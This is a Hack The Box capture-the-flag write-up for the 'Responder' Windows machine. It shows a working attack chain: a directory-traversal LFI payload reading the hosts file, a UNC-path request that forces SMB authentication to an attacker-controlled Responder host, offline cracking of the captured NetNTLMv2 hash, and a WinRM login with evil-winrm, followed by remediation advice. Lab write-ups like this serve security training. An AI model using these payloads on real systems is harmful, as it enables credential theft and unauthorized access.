# Hack The Box: Responder

- *Platform:* Hack The Box (Starting Point)
- *Difficulty:* Very Easy
- *OS:* Windows
- *Topics:* Virtual Hosts, Local File Inclusion (LFI), UNC Paths / RFI, LLMNR/NBT-NS Poisoning, Responder, NetNTLMv2 Cracking, WinRM

---

## 🎯 Objective
Enumerate the web application, discover a Local File Inclusion (LFI) vulnerability, force Windows SMB authentication via a UNC path, capture a NetNTLMv2 hash using Responder, crack it offline, and access the machine via WinRM.

---

## 🔍 1. Enumeration

### Nmap Scan
bash
nmap -Pn -sV -p 80,5985,7680 <TARGET_IP>


*Open Ports:*
- 80/tcp — Apache httpd 2.4.52 (Win64) PHP/8.1.1
- 5985/tcp — Microsoft HTTPAPI httpd 2.0 (WinRM)
- 7680/tcp — pando-pub

### Virtual Host Discovery
The web page redirected to unika.htb. Mapped it locally via /etc/hosts:
bash
echo "<TARGET_IP> unika.htb" | sudo tee -a /etc/hosts
curl -4 -i http://unika.htb/


### URL Parameter Enumeration
Filtered the HTML for navigation/include links:
bash
curl -4 -s http://unika.htb/index.php | grep -i "page="

*Result:*
html
<a href="/index.php?page=french.html">FR</a>
<a href="/index.php?page=german.html">DE</a>


---

## 💥 2. Exploitation Chain

### Step 1: Confirm Local File Inclusion (LFI)
Used directory traversal to read the Windows hosts file:
bash
curl -4 -s "http://unika.htb/index.php?page=../../../../../../windows/system32/drivers/etc/hosts"

*Result:* Windows hosts file contents confirmed LFI.

### Step 2: Trigger SMB Authentication via UNC Path
Started Responder on the VPN tunnel:
bash
sudo responder -I tun0

(Uppercase -I specifies the interface tun0.)

Triggered a remote SMB connection through the page parameter:
bash
curl -4 -s "http://unika.htb/index.php?page=//<KALI_TUN0_IP>/somefile"

Windows attempted to authenticate to our SMB server, and Responder captured the *NetNTLMv2 hash*.

### Step 3: Crack the NetNTLMv2 Hash
Saved the captured hash line (Administrator::RESPONDER:...) into hash.txt:
bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt

*Recovered Password:* <REDACTED>

### Step 4: Access via WinRM
Connected to the Windows target over port 5985:
bash
evil-winrm -i <TARGET_IP> -u Administrator -p <REDACTED_PASSWORD>


Read the flag from the desktop:
powershell
type C:\Users\mike\Desktop\flag.txt

*Flag:* <REDACTED>

---

## 🛡️ 4. Remediation
- *Disable LLMNR and NBT-NS* via Group Policy to prevent credential hash leakage on the local network.
- Enforce *SMB Signing* and restrict SMB traffic to trusted hosts.
- Validate file inclusion inputs strictly; never pass user input directly to include()/require().
- Use *strong, unique passwords* and disable default/weak credentials.
- Restrict WinRM (5985/5986) to management networks and enforce MFA where possible.

---

## 🧠 5. Key Takeaways
- ?page= parameters are prime targets for LFI/RFI testing.
- On Windows, UNC paths (//<IP>/share) can force SMB authentication to an attacker-controlled host.
- *Responder* poisons LLMNR/NBT-NS/mDNS and captures NetNTLMv2 hashes.
- Captured NetNTLMv2 hashes can be cracked offline and used for *WinRM* access.
